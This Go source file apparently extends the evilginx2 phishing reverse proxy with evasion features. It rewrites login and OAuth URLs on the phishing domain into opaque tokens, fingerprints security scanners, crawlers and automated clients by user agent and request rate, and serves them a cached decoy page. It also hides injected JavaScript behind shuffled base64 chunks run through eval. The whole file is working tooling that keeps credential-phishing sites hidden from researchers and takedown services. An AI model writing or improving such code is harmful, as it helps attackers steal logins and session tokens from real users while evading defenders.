package core

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/elazarl/goproxy"
	"github.com/kgretzky/evilginx2/log"
)

var OBFUSCATION_LEVELS = []string{"off", "low", "medium", "high", "ultra"}

// botUAIndicators — substring matches against lowercased User-Agent.
// NOTE: bare "bot" was removed deliberately: it matches real devices like
// CUBOT Android phones (UA contains "CUBOT" -> lower "cubot" -> "bot").
// Word-boundary tokens below catch Googlebot/bingbot/Slackbot while leaving
// consumer UAs alone.
var botUAIndicators = []string{
	"headlesschrome", "phantomjs", "selenium", "puppeteer",
	"curl/", "wget/", "python-requests", "go-http-client",
	"scrapy", "nikto", "sqlmap", "nmap", "masscan", "zgrab",
	"censys", "shodan",
	"bot/", "bot ", "/bot", "bot;", "bot(",
	"crawler", "spider",
}

const (
	rwTokenTTL     = 30 * 60 // seconds
	rwTokenMax     = 1000
	decoyCacheTTL  = 5 * 60 // seconds
	decoyCacheMax  = 64
	botVelocityWin = 60 // seconds
	botVelocityMax = 15 // distinct paths per window
)

// Hoisted regexps - previously compiled on every request.
var (
	rewriteURLRe   = regexp.MustCompile(`https?://[^\s"'<>]+`)
	jsBlockComment = regexp.MustCompile(`/\*[\s\S]*?\*/`)
	htmlCommentRe  = regexp.MustCompile(`<!--[\s\S]*?-->`)
	htmlTagSpaceRe = regexp.MustCompile(`>\s+<`)
)

type rwTokenEntry struct {
	full string
	ts   int64
}

type decoyCacheEntry struct {
	body        []byte
	contentType string
	status      int
	ts          int64
}

// =====================
// Tier 2: URL rewriting
// =====================

func (p *HttpProxy) storeRewriteToken(path, query string) string {
	full := path
	if query != "" {
		full += "?" + query
	}
	h := sha256.Sum256([]byte(full))
	token := hex.EncodeToString(h[:8])

	now := time.Now().Unix()
	p.rw_mtx.Lock()
	if p.rw_tokens == nil {
		p.rw_tokens = make(map[string]rwTokenEntry)
	}
	p.rw_tokens[token] = rwTokenEntry{full: full, ts: now}
	if len(p.rw_tokens) > rwTokenMax {
		for k, e := range p.rw_tokens {
			if now-e.ts > rwTokenTTL {
				delete(p.rw_tokens, k)
			}
		}
	}
	p.rw_mtx.Unlock()
	return token
}

func (p *HttpProxy) resolveRewriteToken(token string) (string, bool) {
	p.rw_mtx.Lock()
	defer p.rw_mtx.Unlock()
	e, ok := p.rw_tokens[token]
	if !ok {
		return "", false
	}
	if time.Now().Unix()-e.ts > rwTokenTTL {
		delete(p.rw_tokens, token)
		return "", false
	}
	return e.full, true
}

func looksLikeAuthPath(path string) bool {
	lp := strings.ToLower(path)
	for _, seg := range []string{
		"/login", "/signin", "/authorize", "/oauth", "/auth",
		"/sso", "/adfs", "/common/oauth2", "/common/oauth",
	} {
		if strings.Contains(lp, seg) {
			return true
		}
	}
	return false
}

// rewriteURLs rewrites client-visible URLs in served bodies so their path is
// replaced with /r/<token>. The rid tracking parameter is preserved.
func (p *HttpProxy) rewriteURLs(pl *Phishlet, body []byte) []byte {
	if !p.cfg.GetRewriteUrls() || pl == nil {
		return body
	}
	phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
	if !ok || phishDomain == "" {
		return body
	}
	var hosts []string
	for _, ph := range pl.proxyHosts {
		hosts = append(hosts, strings.ToLower(combineHost(ph.phish_subdomain, phishDomain)))
	}

	return []byte(rewriteURLRe.ReplaceAllStringFunc(string(body), func(raw string) string {
		trimmed := strings.TrimRight(raw, `,);`)
		trailing := raw[len(trimmed):]
		u, err := url.Parse(trimmed)
		if err != nil {
			return raw
		}
		host := strings.ToLower(u.Hostname())
		matched := false
		for _, h := range hosts {
			if host == h {
				matched = true
				break
			}
		}
		if !matched || !looksLikeAuthPath(u.Path) {
			return raw
		}
		if strings.HasPrefix(u.Path, "/r/") {
			return raw
		}
		rid := u.Query().Get("rid")
		token := p.storeRewriteToken(u.Path, u.RawQuery)
		u.Path = "/r/" + token
		u.RawQuery = ""
		if rid != "" {
			u.RawQuery = "rid=" + url.QueryEscape(rid)
		}
		return u.String() + trailing
	}))
}

// =====================
// Tier 2: Botguard
// =====================

func isStaticAsset(path string) bool {
	lp := strings.ToLower(path)
	if strings.HasPrefix(lp, "/s/") {
		return true
	}
	for _, ext := range []string{
		".css", ".js", ".png", ".jpg", ".jpeg", ".gif", ".svg",
		".ico", ".woff", ".woff2", ".ttf", ".eot", ".map",
	} {
		if strings.HasSuffix(lp, ext) {
			return true
		}
	}
	return false
}

// botguardCheck returns true when the request should be treated as a bot or
// scanner. It combines UA/header heuristics with per-IP request-velocity
// analysis. Static assets and whitelisted/session IPs are exempt.
func (p *HttpProxy) botguardCheck(req *http.Request, from_ip string, pl *Phishlet) bool {
	if !p.cfg.GetBotguard() {
		return false
	}
	if isStaticAsset(req.URL.Path) {
		return false
	}
	if pl != nil && p.isWhitelistedIP(from_ip, pl.Name) {
		return false
	}

	ua := strings.ToLower(req.UserAgent())
	for _, ind := range botUAIndicators {
		if strings.Contains(ua, ind) {
			log.Debug("botguard: UA indicator '%s' matched for %s", ind, from_ip)
			return true
		}
	}

	// Missing Accept-Language is a soft signal: privacy-hardened browsers
	// (Brave with language spoofing, Firefox privacy.spoof_english, Tor) omit
	// or strip it. Only combine with velocity, not a standalone verdict.
	if req.Header.Get("Accept-Language") == "" && p.botguardIPVelocity(from_ip, req.URL.Path) {
		log.Debug("botguard: missing Accept-Language + velocity for %s", from_ip)
		return true
	}
	return p.botguardIPVelocity(from_ip, req.URL.Path)
}

func (p *HttpProxy) botguardIPVelocity(ip, path string) bool {
	p.bg_mtx.Lock()
	defer p.bg_mtx.Unlock()

	now := time.Now().Unix()
	if p.bg_ip_paths == nil {
		p.bg_ip_paths = make(map[string]map[string]int64)
	}
	paths, ok := p.bg_ip_paths[ip]
	if !ok {
		paths = make(map[string]int64)
		p.bg_ip_paths[ip] = paths
	}
	paths[path] = now

	for k, t := range paths {
		if now-t > botVelocityWin {
			delete(paths, k)
		}
	}
	if len(paths) > botVelocityMax {
		log.Debug("botguard: IP velocity exceeded (%d distinct paths) for %s", len(paths), ip)
		return true
	}
	return false
}

// serveDecoy reverse-proxies the configured decoy site so the visitor sees a
// legitimate-looking page on the phishing domain instead of a redirect or 403.
// The upstream fetch is routed through the fingerprinted transport (when
// enabled) and the response body is cached to avoid per-request fan-out.
func (p *HttpProxy) serveDecoy(req *http.Request) (*http.Request, *http.Response) {
	decoyURL := p.cfg.general.UnauthUrl
	if pl := p.getPhishletByPhishHost(req.Host); pl != nil {
		if u, ok := p.cfg.GetSiteUnauthUrl(pl.Name); ok && u != "" {
			decoyURL = u
		}
	}
	if decoyURL == "" {
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}

	now := time.Now().Unix()
	p.dc_mtx.Lock()
	if p.dc_cache != nil {
		if e, ok := p.dc_cache[decoyURL]; ok && now-e.ts <= decoyCacheTTL {
			p.dc_mtx.Unlock()
			return req, goproxy.NewResponse(req, e.contentType, e.status, string(e.body))
		}
	}
	p.dc_mtx.Unlock()

	// route through the fingerprinted transport when active; otherwise use the
	// shared default transport so connections pool instead of per-request dials
	var tr http.RoundTripper = http.DefaultTransport
	if rt, err := p.getFingerprintRT(); err == nil && rt != nil {
		tr = rt
	}
	client := &http.Client{Transport: tr, Timeout: 15 * time.Second}
	upstream, err := client.Get(decoyURL)
	if err != nil {
		log.Debug("decoy: fetch failed: %v", err)
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}
	defer upstream.Body.Close()

	body, err := io.ReadAll(upstream.Body)
	if err != nil {
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}
	ct := upstream.Header.Get("Content-Type")
	if ct == "" {
		ct = "text/html"
	}

	p.dc_mtx.Lock()
	if p.dc_cache == nil {
		p.dc_cache = make(map[string]decoyCacheEntry)
	}
	if len(p.dc_cache) > decoyCacheMax {
		for k, e := range p.dc_cache {
			if now-e.ts > decoyCacheTTL {
				delete(p.dc_cache, k)
			}
		}
	}
	p.dc_cache[decoyURL] = decoyCacheEntry{
		body:        body,
		contentType: ct,
		status:      upstream.StatusCode,
		ts:          now,
	}
	p.dc_mtx.Unlock()

	return req, goproxy.NewResponse(req, ct, upstream.StatusCode, string(body))
}

// =====================
// Tier 2: Obfuscation
// =====================

// stripJSComments removes block comments only.
//
// NOTE: line-comment stripping (//[^\n]*) and whitespace collapsing (\s+)
// were removed on purpose:
//   - "//" inside a URL string literal ("https://example.com") matches the
//     line-comment regex and gets truncated to "https:" - every URL in the
//     script is mangled.
//   - collapsing \s+ removes newlines, and JS Automatic Semicolon Insertion
//     depends on them: "var x = 1\nvar y = 2" -> "var x = 1 var y = 2" ->
//     syntax error. Every script with implicit line-terminated statements
//     dies.
//
// Block comments are the only safe strip. Even those can theoretically appear
// inside a regex literal, so "low" is still the weakest safe level - but it
// no longer breaks URLs or ASI.
func stripJSComments(s string) string {
	s = jsBlockComment.ReplaceAllString(s, "")
	return strings.TrimSpace(s)
}

func obfuscateJSChunked(script string, withDecoys bool) string {
	// RawStdEncoding (no "=" padding). StdEncoding pads the trailing chunk
	// with '=', and permuting chunks moves the '=' mid-string -> atob() fails
	// on most browsers. Browsers' atob accepts unpadded base64, so raw is the
	// correct choice here.
	b64 := base64.RawStdEncoding.EncodeToString([]byte(script))
	const chunkSize = 6
	var chunks []string
	for i := 0; i < len(b64); i += chunkSize {
		end := i + chunkSize
		if end > len(b64) {
			end = len(b64)
		}
		chunks = append(chunks, b64[i:end])
	}
	n := len(chunks)
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	perm := rng.Perm(n)

	// arrParts[perm[i]] = chunks[i], so to read back chunks[i] we need
	// _a[perm[i]] -> _o[i] = perm[i]. Building the inverse (the previous code)
	// reorders the chunks and eval(atob(_s)) executes garbage JS.
	var arrParts, ordParts []string
	for _, idx := range perm {
		arrParts = append(arrParts, "'"+chunks[idx]+"'")
	}
	for i := 0; i < n; i++ {
		ordParts = append(ordParts, strconv.Itoa(perm[i]))
	}

	js := "var _a=[" + strings.Join(arrParts, ",") + "];" +
		"var _o=[" + strings.Join(ordParts, ",") + "];" +
		"var _s='';for(var i=0;i<_o.length;i++)_s+=_a[_o[i]];" +
		"eval(atob(_s));"
	if withDecoys {
		js = "function _d(){return 0};" + js + ";_d();"
	}
	return js
}

// obfuscateJS applies the configured obfuscation level to an injected script.
func obfuscateJS(script, level string) string {
	switch level {
	case "low":
		return stripJSComments(script)
	case "medium":
		b64 := base64.StdEncoding.EncodeToString([]byte(script))
		return "eval(atob('" + b64 + "'));"
	case "high":
		return obfuscateJSChunked(script, false)
	case "ultra":
		return obfuscateJSChunked(script, true)
	default:
		return script
	}
}

// obfuscateHTML strips HTML comments and collapses inter-tag whitespace.
func obfuscateHTML(body []byte) []byte {
	s := string(body)
	s = htmlCommentRe.ReplaceAllString(s, "")
	s = htmlTagSpaceRe.ReplaceAllString(s, "><")
	return []byte(s)
}

// formatObfuscationLevels is a small helper for help output / error messages.
func formatObfuscationLevels() string {
	return fmt.Sprintf("%v", OBFUSCATION_LEVELS)
}
